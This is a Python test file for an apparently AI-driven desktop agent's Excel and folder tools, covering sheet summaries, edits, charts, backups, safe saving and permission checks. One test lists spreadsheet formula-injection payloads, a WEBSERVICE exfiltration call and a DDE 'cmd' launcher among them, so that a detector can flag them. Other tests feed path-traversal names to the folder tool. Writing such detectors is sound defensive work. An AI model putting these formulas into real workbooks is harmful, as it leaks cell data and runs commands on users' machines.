"""엑셀과 폴더를 직접 다루는 도구. 엑셀 시험은 보이지 않는 엑셀을 따로 띄워서 하므로 사용자의 엑셀을 건드리지 않는다."""

from __future__ import annotations

import json
import threading
from contextlib import nullcontext
from datetime import datetime
from pathlib import Path
from types import SimpleNamespace

import cv2
import numpy as np
import pytest
import pythoncom
import pywintypes
import win32api
import win32com.client
import win32con
import win32event

from fake_claude import FakeClaude, say, script, use
from livepilot import config, excel, folder, win
from livepilot.body import describe
from livepilot.guard import Target


def alone(work):
    """LivePilot처럼 다른 스레드에서 한다."""
    done = []

    def run():
        try:
            done.append(work())
        except Exception as error:
            done.append(error)

    thread = threading.Thread(target=run)
    thread.start()
    thread.join()
    if isinstance(done[0], Exception):
        raise done[0]
    return done[0]


@pytest.fixture(scope="module")
def office():
    pythoncom.CoInitialize()
    try:
        app = win32com.client.dynamic.Dispatch(win32com.client.DispatchEx("Excel.Application")._oleobj_)
    except pywintypes.com_error:
        pytest.skip("엑셀이 없습니다")
    app.DisplayAlerts = False
    mine = win32api.OpenProcess(win32con.PROCESS_TERMINATE | win32con.SYNCHRONIZE, False, win.window_pid(app.Hwnd))
    yield app
    app.Quit()
    del app
    if win32event.WaitForSingleObject(mine, 3000) != win32event.WAIT_OBJECT_0:  # 시험이 실패하면 그 기록이 엑셀을 붙들고 있다
        win32api.TerminateProcess(mine, 0)


@pytest.fixture
def book(office, tmp_path, monkeypatch):
    """값이 든 새 통합 문서. `read`와 `edit`로 도구를 쓴다."""
    monkeypatch.setattr(config, "HOME", tmp_path)
    made, hwnd = office.Workbooks.Add(), office.Hwnd

    def fill(rows, at="A1"):
        page = made.ActiveSheet
        top = page.Range(at)
        page.Range(top, page.Cells(top.Row + len(rows) - 1, top.Column + len(rows[0]) - 1)).Value = rows
        return page

    def through(work):
        def run():
            with excel.reach(hwnd) as app:
                return work(app)
        return alone(run)

    yield SimpleNamespace(book=made, fill=fill, read=lambda *a: through(lambda app: excel.look(app, *a)),
                          edit=lambda **a: through(lambda app: excel.edit(app, lambda: None, **a)))
    made.Close(False)


SALES = (("월", "서울", "부산"), ("7월", 820, 540), ("8월", 910, 610), ("9월", 760, 580))


# ---------------------------------------------------------------- 엑셀 읽기


def test_a_small_sheet_is_read_whole(book):
    book.fill(SALES)
    said = book.read()
    assert "\tA\tB\tC\n1\t월\t서울\t부산\n2\t7월\t820\t540" in said
    assert book.read("", "B2:B3").splitlines() == ["\tB", "2\t820", "3\t910"]


def test_a_large_sheet_is_summed_up_over_all_rows(book):
    day = "2026-07-01"
    rows = [("날짜", "담당", "금액", "번호")] + [(day, ("가영", "나준", None)[n % 3], n, f"{n:05}") for n in range(300)]
    page = book.fill(rows)
    page.Range("D2:D301").NumberFormat = "@"
    page.Range("D2:D301").Value = [(f"{n:05}",) for n in range(300)]
    page.Range("C10").Formula = "=1/0"
    said = book.read()
    assert "A 날짜: 300 dates from 2026-07-01 to 2026-07-01" in said
    assert "2 different: '가영' 100×, '나준' 100×; 100 empty in rows 4, 7, 10" in said and "and 92 more" in said
    assert "299 numbers from 0 to 299" in said and "1 errors in rows 10" in said
    assert "300 of the texts look like numbers but are text" in said and "301\t" not in said


def test_what_is_in_a_column_is_told_in_a_line():
    assert excel._sum_up([1.0, 2.5, None, "x"], 2) == "2 numbers from 1 to 2.5, sum 3.5; 1 texts, 1 different: 'x' 1×; 1 empty in rows 4"
    assert [excel._letter(n) for n in (1, 26, 27, 703)] == ["A", "Z", "AA", "AAA"]
    assert excel._paint("#FF8000") == 0x0080FF


# ---------------------------------------------------------------- 엑셀 고치기


def test_a_table_and_its_chart_are_made_in_one_step(book):
    page = book.fill(SALES)
    said = book.edit(add_sheet="요약", cells=[
        {"at": "A1", "rows": [["지점별 상반기와 하반기를 한눈에 보는 아주 긴 제목"], ["", "2026-07-01", "2026-08-01", "합계"], ["서울"], ["부산"]]},
        {"at": "B3:C3", "formula": f"=INDEX({page.Name}!$B$2:$B$4,COLUMN()-1)"},
        {"at": "B4:C4", "formula": f"=INDEX({page.Name}!$C$2:$C$4,COLUMN()-1)"},
        {"at": "D3:D4", "formula": "=SUM(B3:C3)"},
    ], formats=[{"range": "B3:D4", "number": "#,##0"}, {"range": "B2:C2", "number": 'm"월"'}, {"range": "A2:D2", "bold": True, "fill": "#112233"},
                {"range": "D2:D4", "border": "all"}],
        charts=[{"title": "합계", "categories": "A3:A4", "series": [{"name": "=D2", "values": "D3:D4"}], "y_title": "만원"}])
    assert "1,730" in said and "부산\t540\t610\t1,150" in said and "7월\t8월" in said, said
    new = book.book.Worksheets("요약")
    assert new.Index == 2  # 있던 시트의 뒤에
    assert isinstance(new.Range("B2").Value, datetime) and new.Range("D4").Formula == "=SUM(B4:C4)" and new.Range("A2").Font.Bold
    assert new.Range("A1").ColumnWidth < 20  # 긴 제목에 맞추지 않는다
    frame = new.ChartObjects(1)
    chart = frame.Chart
    assert chart.ChartType == 51 and chart.ChartTitle.Text == "합계" and chart.Axes(2).AxisTitle.Text == "만원"
    assert chart.Axes(2).MinimumScale == 0 and chart.SeriesCollection(1).HasDataLabels and not chart.HasLegend
    assert frame.Width >= 600 and frame.Left >= new.Range("D1").Left + new.Range("D1").Width


def test_a_chart_is_changed_without_touching_the_rest(book):
    book.fill(SALES)
    book.edit(charts=[{"categories": "A2:A4", "series": [{"name": "=B1", "values": "B2:B4"}, {"name": "=C1", "values": "C2:C4"}]}])
    said = book.edit(charts=[{"chart": 1, "type": "line", "title": "매출", "legend": "right", "series": [
        {"name": "부산", "color": "#FF0000", "width_pt": 5}]}])
    chart = book.book.ActiveSheet.ChartObjects(1).Chart
    line, other = chart.SeriesCollection(2), chart.SeriesCollection(1)
    assert "Chart 1 changed" in said and chart.ChartType == 65 and chart.Legend.Position == -4152
    assert line.Format.Line.ForeColor.RGB == 255 and line.Format.Line.Weight == 5 and other.Format.Line.Weight < 4
    assert "Chart 1: line, title '매출', series '서울', '부산'" in book.read()
    assert "Chart deleted." in book.edit(charts=[{"chart": 1, "delete": True}]) and book.book.ActiveSheet.ChartObjects().Count == 0


def test_replacing_is_told_and_a_copy_from_before_is_kept(book, tmp_path, office):
    page = book.fill(SALES)
    page.Columns(1).ColumnWidth = 30
    said = book.edit(cells=[{"at": "A2:C2", "rows": [["7", 1, "=B2*2"]]}, {"at": "E1", "rows": [["007"]], "text": True}])
    assert "3 cells that held something else were replaced." in said and page.Range("C2").Value == 2 and page.Range("E1").Value == "007"
    assert page.Range("A1").ColumnWidth == 30  # 사용자가 넓혀 둔 열은 좁히지 않는다
    (kept,) = (tmp_path / "backup").iterdir()
    before = office.Workbooks.Open(str(kept))
    assert before.ActiveSheet.Range("B2").Value == 820
    before.Close(False)


def test_it_saves_only_when_asked(book, tmp_path):
    page = book.fill(SALES)
    assert "NOT saved: this workbook has no file yet" in book.edit(cells=[{"at": "E1", "rows": [[1]]}], save=True)
    book.book.SaveAs(str(tmp_path / "장부.xlsx"))
    assert "Not saved yet." in book.edit(cells=[{"at": "E1", "rows": [[2]]}]) and not book.book.Saved
    assert "\nSaved." in book.edit(cells=[{"at": "E1", "rows": [[3]]}], save=True) and book.book.Saved and page.Range("E1").Value == 3
    book.book.SaveAs(str(tmp_path / "장부.csv"), 62)
    assert "NOT saved: Excel will ask" in book.edit(cells=[{"at": "E1", "rows": [[4]]}], save=True)


def test_only_a_few_copies_are_kept(tmp_path, monkeypatch):
    monkeypatch.setattr(config, "HOME", tmp_path)
    (tmp_path / "backup").mkdir()
    for n in range(15):
        (tmp_path / "backup" / f"20260101-0000{n:02} 장부.xlsx").touch()
    path = excel._keep(SimpleNamespace(Name="장부.xlsx", SaveCopyAs=lambda path: Path(path).touch()))
    left = sorted(each.name for each in (tmp_path / "backup").iterdir())
    assert len(left) == excel.KEPT and Path(path).name == left[-1]


@pytest.mark.parametrize("wish, said", [
    ({"sheet": "없음"}, "no sheet '없음'"), ({"cells": [{"at": "??", "rows": [[1]]}]}, "not a range"),
    ({"cells": [{"at": "A9"}]}, "give `rows` or `formula`"), ({"charts": [{"chart": 3}]}, "no chart 3"),
    ({"charts": [{"title": "a"}]}, "needs `series`"), ({"cells": [{"at": "A9", "formula": "=SUM("}]}, "Excel refused")])
def test_a_wrong_wish_is_explained(book, wish, said):
    page = book.fill(SALES)
    with pytest.raises(ValueError, match=said):
        book.edit(**wish)
    assert page.ChartObjects().Count == 0


def test_errors_in_cells_are_told(book):
    book.fill(SALES)
    assert "Errors in E1." in book.edit(cells=[{"at": "E1", "formula": "=B1+1"}])


@pytest.mark.parametrize("busy", [pywintypes.com_error(-2147418111, "호출 거부", None, None), AttributeError("Excel.Application.ActiveWorkbook")])
def test_a_busy_excel_is_explained(monkeypatch, busy):
    class App:
        @property
        def ActiveWorkbook(self):
            raise busy

    monkeypatch.setattr(excel, "_window", lambda hwnd: SimpleNamespace(Application=App()))
    monkeypatch.setattr(excel.time, "sleep", lambda s: None)
    with pytest.raises(ValueError, match="Excel is busy"), excel.reach(1):
        pass


def test_a_window_without_a_workbook_is_explained():
    with pytest.raises(ValueError, match="No workbook"), excel.reach(win.foreground()):
        pass


@pytest.mark.parametrize("formula, bad", [
    ('=WEBSERVICE("http://a/"&A1)', True), ('=IF(1,image("http://a"))', True), ("=cmd|' /C calc'!A0", True), ("+HYPERLINK(A1)", True),
    ('=SUMIFS(장부!$G:$G,장부!$B:$B,"IMAGE(1)")', False), ("IMAGE(1)은 글이다", False), ('=A1&"|"', False), ("=SUM(B2:B4)", False)])
def test_formulas_that_reach_outside_are_noticed(formula, bad):
    assert bool(excel.outward([{"at": "A1", "formula": formula}])) == bad
    assert bool(excel.outward([{"at": "A1", "rows": [[1, None, formula]]}])) == bad


# ---------------------------------------------------------------- 폴더


@pytest.fixture
def photos(tmp_path):
    place = tmp_path / "사진"
    place.mkdir()
    for n in range(1, 6):
        cv2.imencode(".png", np.full((90, 160, 3), n * 40, np.uint8))[1].tofile(place / f"IMG_{n}.png")
    (place / "메모.txt").write_text("안녕", encoding="utf-8")
    return place


def arrange(place, moves=(), renames=(), folders=()):
    return alone(lambda: folder.carry_out(place, *folder.plan(place, moves, renames, folders)))


def names(place) -> set[str]:
    return {str(each.relative_to(place)).replace("\\", "/") for each in place.rglob("*")}


def test_files_are_divided_and_renamed_in_one_step(photos):
    said = arrange(photos, [{"names": ["IMG_1.png", "IMG_2"], "to": "영수증/7월"}, {"names": ["IMG_3.png"], "to": "지도"}],
                   [{"from": "IMG_4.png", "to": "표지"}], ["빈 폴더"])
    assert "4 folders made, 4 files" in said and "표지.png" in said
    assert names(photos) == {"영수증", "영수증/7월", "영수증/7월/IMG_1.png", "영수증/7월/IMG_2.png", "지도", "지도/IMG_3.png", "표지.png",
                             "빈 폴더", "IMG_5.png", "메모.txt"}
    arrange(photos, [{"names": ["지도/IMG_3.png"], "to": "."}], [{"from": "IMG_5.png", "to": "img_5.PNG"}])
    assert {"IMG_3.png", "img_5.PNG"} <= names(photos)


def test_files_get_a_new_name_on_the_way(photos):
    arrange(photos, [{"names": ["IMG_1.png", "IMG_2.png"], "to": "영수증"}], [{"from": "IMG_1.png", "to": "늘봄분식 8500원"},
                                                                           {"from": "IMG_3.png", "to": "표지.png"}])
    assert names(photos) == {"영수증", "영수증/늘봄분식 8500원.png", "영수증/IMG_2.png", "표지.png", "IMG_4.png", "IMG_5.png", "메모.txt"}


@pytest.mark.parametrize("wish, said", [
    ({"moves": [{"names": ["IMG_1.png", "없는 것"], "to": "a"}]}, "not in this folder"), ({"moves": [{"names": ["../x"], "to": "a"}]}, "inside"),
    ({"moves": [{"names": ["IMG_1.png"], "to": "../a"}]}, "inside"), ({"moves": [{"names": ["IMG_1.png"], "to": "C:/a"}]}, "inside"),
    ({"moves": [{"names": ["IMG_1.png"], "to": "/a"}]}, "inside"),
    ({"renames": [{"from": "IMG_1.png", "to": "IMG_2.png"}]}, "two files"), ({"renames": [{"from": "IMG_1.png", "to": "a/b"}]}, "valid"),
    ({"renames": [{"from": "IMG_1.png", "to": "a"}, {"from": "IMG_2.png", "to": "a"}]}, "two files"),
    ({"moves": [{"names": ["IMG_1.png"], "to": "a"}, {"names": ["IMG_1.png"], "to": "b"}]}, "named twice"),
    ({"renames": [{"from": "IMG_1.png", "to": "a"}, {"from": "IMG_1.png", "to": "b"}]}, "named twice"),
    ({"moves": [{"names": ["IMG_1.png"], "to": "메모.txt"}]}, "not a folder")])
def test_if_one_thing_does_not_fit_nothing_is_done(photos, wish, said):
    before = names(photos)
    with pytest.raises(ValueError, match=said):
        arrange(photos, **wish)
    assert names(photos) == before


def test_a_file_in_use_is_told(photos):
    with (photos / "IMG_1.png").open("rb"), pytest.raises(ValueError, match="1 of 2 done.*IMG_1.png"):
        arrange(photos, [{"names": ["IMG_1.png", "IMG_2.png"], "to": "a"}])
    assert {"IMG_1.png", "a/IMG_2.png"} <= names(photos)


def test_a_folder_is_listed_and_its_photos_shown(photos, monkeypatch):
    said, sheets = folder.look(photos)
    assert "6 files, 0 folders" in said and "메모.txt | 1 KB |" in said and not sheets
    monkeypatch.setattr(folder, "SHEETS", 1)
    monkeypatch.setattr(folder, "GRID", (2, 2))
    (photos / "IMG_2.png").write_bytes(b"broken")
    said, sheets = folder.look(photos, True)
    assert "1: IMG_1.png" in said and "start=4" in said and "1 files that are no pictures" in said
    assert len(sheets) == 1 and sheets[0].shape == (720, 1280, 3) and sheets[0][180, 320, 0] == 40
    assert "5: IMG_5.png" in folder.look(photos, True, 4)[0]


def test_folders_windows_needs_are_private():
    assert all(folder.private(Path(each)) for each in ("C:/", "C:/Windows/System32", Path.home(), Path.home() / "AppData/Local/x"))
    assert not folder.private(Path.home() / "Desktop") and not folder.private(Path("C:/work/a"))


# ---------------------------------------------------------------- LivePilot 안에서


def test_the_tools_work_only_on_the_window_they_are_for(start, monkeypatch):
    agent, _ = start(FakeClaude(script([say("끝")])))
    body = agent.body
    focus = lambda app: setattr(body, "inspector", SimpleNamespace(focused=lambda: Target(app=app), at=None))
    focus("chrome.exe")
    for name in ("read_sheet", "edit_sheet", "list_files", "arrange_files"):
        with pytest.raises(ValueError, match="in front"):
            body.judge(name, {})
    focus("excel.exe")
    assert body.judge("read_sheet", {}).action == body.judge("edit_sheet", {"cells": [{"at": "A1", "rows": [["=A2"]]}]}).action == "allow"
    assert body.judge("edit_sheet", {"cells": [{"at": "A1", "formula": '=WEBSERVICE("http://a")'}]}).action == "ask"
    body.screen.hidden = {"excel.exe"}
    with pytest.raises(ValueError, match="hidden this window"):
        body.judge("read_sheet", {})
    focus("explorer.exe")
    monkeypatch.setattr(folder, "shown", lambda hwnd: Path("C:/Windows"))
    assert body.judge("list_files", {}).action == "allow" and body.judge("arrange_files", {}).action == "ask"
    monkeypatch.setattr(folder, "shown", lambda hwnd: Path("C:/work"))
    assert body.judge("arrange_files", {}).action == "allow"


def test_what_cells_and_files_hold_stays_out_of_the_log(start, monkeypatch, tmp_path, photos):
    monkeypatch.setattr(folder, "shown", lambda hwnd: photos)
    monkeypatch.setattr(folder, "SYSTEM", [])
    monkeypatch.setattr(excel, "reach", lambda hwnd: nullcontext(None))
    monkeypatch.setattr(excel, "look", lambda app, sheet, area: "비밀 내용")
    monkeypatch.setattr(excel, "edit", lambda app, check, **args: "비밀 결과")
    server = FakeClaude(script([use("list_files", pictures=True), use("arrange_files", moves=[{"names": ["IMG_1.png"], "to": "비밀 폴더"}])],
                               [use("read_sheet"), use("edit_sheet", cells=[{"at": "A1", "rows": [["비밀 값"]]}])], [say("끝")]))
    agent, events = start(server)
    apps = iter(["explorer.exe", "explorer.exe", "excel.exe", "excel.exe"])
    agent.body.inspector = SimpleNamespace(focused=lambda: Target(app=next(apps)), at=None)
    agent.submit("정리해 줘")
    said = events.wait("action", name="edit_sheet", timeout=15)
    assert said["result"] == "비밀 결과" and (photos / "비밀 폴더" / "IMG_1.png").exists()
    events.wait("state", state="idle", timeout=15)
    logged = "".join(each.read_text(encoding="utf-8") for each in tmp_path.glob("*.jsonl"))
    assert '"cells": 1' in logged and '"moves": 1' in logged
    assert "비밀" not in logged and "IMG_" not in logged and "비밀" not in json.dumps(logged, ensure_ascii=False)


def test_every_step_has_a_plain_name():
    assert describe("edit_sheet", {"add_sheet": "요약", "cells": [{}], "charts": [{}]}) == "엑셀 고치기 (새 시트, 칸, 차트)"
    assert describe("arrange_files", {"moves": [{"names": ["a", "b"], "to": "c"}], "renames": [{}]}) == "파일 3개 나누고 이름 바꾸기"
    assert describe("arrange_files", {"folders": ["a"]}) == "폴더 만들기" and describe("list_files", {"pictures": True}) == "폴더에 든 사진 보기"
